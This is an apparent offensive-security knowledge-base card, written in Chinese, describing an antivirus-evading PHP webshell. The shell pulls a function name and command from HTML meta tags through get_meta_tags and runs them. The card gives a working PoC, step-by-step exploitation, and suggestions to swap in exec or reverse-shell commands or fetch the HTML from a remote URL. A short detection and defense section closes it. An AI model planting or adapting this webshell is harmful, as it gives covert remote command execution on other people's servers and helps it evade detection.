---
id: web-php-rce-get-meta-tags-meta-tag-function-call
title: PHP 免杀 webshell：get_meta_tags 从 HTML meta 标签取函数名与参数并动态调用
type: scenario
domain: web
path: web/php/rce
technique: php-get-meta-tags-meta-function-call
tags:
- php
- rce
- webshell
- defense-evasion
- get-meta-tags
- input-channel
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1034
  verified_at: '2026-12-10T08:56:41+08:00'
  notes: 已对照原文与图01核对：get_meta_tags 解析 HTML meta，author=system、keywords=whoami 作变量函数调用，PoC 与原文一致；卡内无 sources/URL/作者/文章ID，路径 web/php/rce 合法；原文未给版本区间，未设 affected_versions。未验证点：未实机执行 PoC。
url: /docs/web/php/rce/web-php-rce-get-meta-tags-meta-tag-function-call/
draft: false
kb_aliases:
- get_meta_tags webshell
- meta 标签传参
- HTML meta author system
- 非常规输入源免杀
- 无 $_GET 函数调用
---

## 一句话结论

PHP webshell 可以完全不在源码里写 `system` 和命令串：先准备一个 HTML 文件，把 `<meta name="author" content="system">`、`<meta name="keywords" content="whoami">` 写好，再用 `get_meta_tags('1.html')['author'](get_meta_tags('1.html')['keywords'])` 把 meta 的 content 当作函数名和实参调用，运行时执行 `system('whoami')`；函数名与参数都来自被解析的外部 HTML，静态查杀只看 shell 源码时看不到危险调用模式。

## 原理

- `get_meta_tags()` 解析文件（本地路径或 URL）头部的 `<meta name=... content=...>` 标签，返回 `name => content` 的关联数组（键小写、点变下划线）。
- PHP 支持变量函数：`$f($arg)` 中 `$f` 为字符串时等价于调用同名函数。`get_meta_tags(...)['author']` 取出 `system` 字符串即可作为函数名，`['keywords']` 取出 `whoami` 作为参数。
- 因为函数名与参数都在运行时从 HTML 文件读取，webshell 源码中只出现 `get_meta_tags` 与数组索引，不出现 `system`、命令字符串或 `$_GET` 直接调用的形态，静态特征检测容易漏报。
- HTML 文件可以由攻击者上传/写入（与 webshell 同目录），或指向攻击者控制的远程 URL（需 allow_url_fopen），形成间接可控输入通道。

## 触发条件

- PHP 未禁用 `get_meta_tags`（默认可用）。
- 目标上存在攻击者可写/可读的 HTML 文件（同目录上传、临时目录、或 allow_url_fopen 下的远程 HTTP 源）。
- 回调目标函数（system/exec/passthru 等）未被 disable_functions 禁用。
- 攻击者已能落地/访问该 webshell 文件。

## 利用步骤

1. 在 webshell 同目录写入 `1.html`：`<meta name="author" content="system"><meta name="keywords" content="whoami">`。
2. 写入 webshell：`<?php echo get_meta_tags('1.html')['author'](get_meta_tags('1.html')['keywords']); ?>`。
3. 访问 webshell，页面回显 `whoami` 结果（原文截图为 `ljl\86135`）。
4. 修改 `keywords` 的 content 执行其他命令；把 `author` 换成 `exec/passthru/shell_exec` 等函数，或把参数换成写文件/反弹命令。

## PoC

```html
<meta name="author" content="system">
<meta name="keywords" content="whoami">
```

```php
<?php
echo get_meta_tags('1.html')['author'](get_meta_tags('1.html')['keywords']);
?>
```

## 变体与关联

- 同族“非常规输入源”webshell：`getallheaders()` 把请求头的名/值当函数名与参数（[[web-php-rce-eval-getallheaders-no-param-function-call]]）；`get_defined_vars()` 走 `$_FILES` 文件名通道（[[web-php-rce-no-param-get-defined-vars-files-channel]]）；`filter_input` 的 `FILTER_CALLBACK` 隐式回调（同文另一场景）。
- 变体：`get_meta_tags` 的 URL 形式可读取远程 HTML；若目标允许上传 HTML 到同目录，可把函数名/命令与 shell 分离投递。
- 边界：HTML 必须位于文件头部 meta 区域；`disable_functions` 禁用目标函数、Web 目录不可写、或 get_meta_tags 被禁用时失效。

## 检测与防御

- 检测：静态扫描 webshell 中出现 `get_meta_tags(` 且其结果被用作变量函数调用（`...['x'](...)`）；同目录出现可疑 `1.html`/meta 文件；Web 进程读取 HTML 并立刻触发命令执行的行为链。
- 防御：`disable_functions` 限制 system/exec/passthru/shell_exec 等；上传目录禁止存放可被脚本解析/读取的配置与 HTML（或彻底禁止 PHP 执行）；启用 webshell 查杀时覆盖“外部数据源函数 + 变量函数”组合特征；最小化 allow_url_fopen。
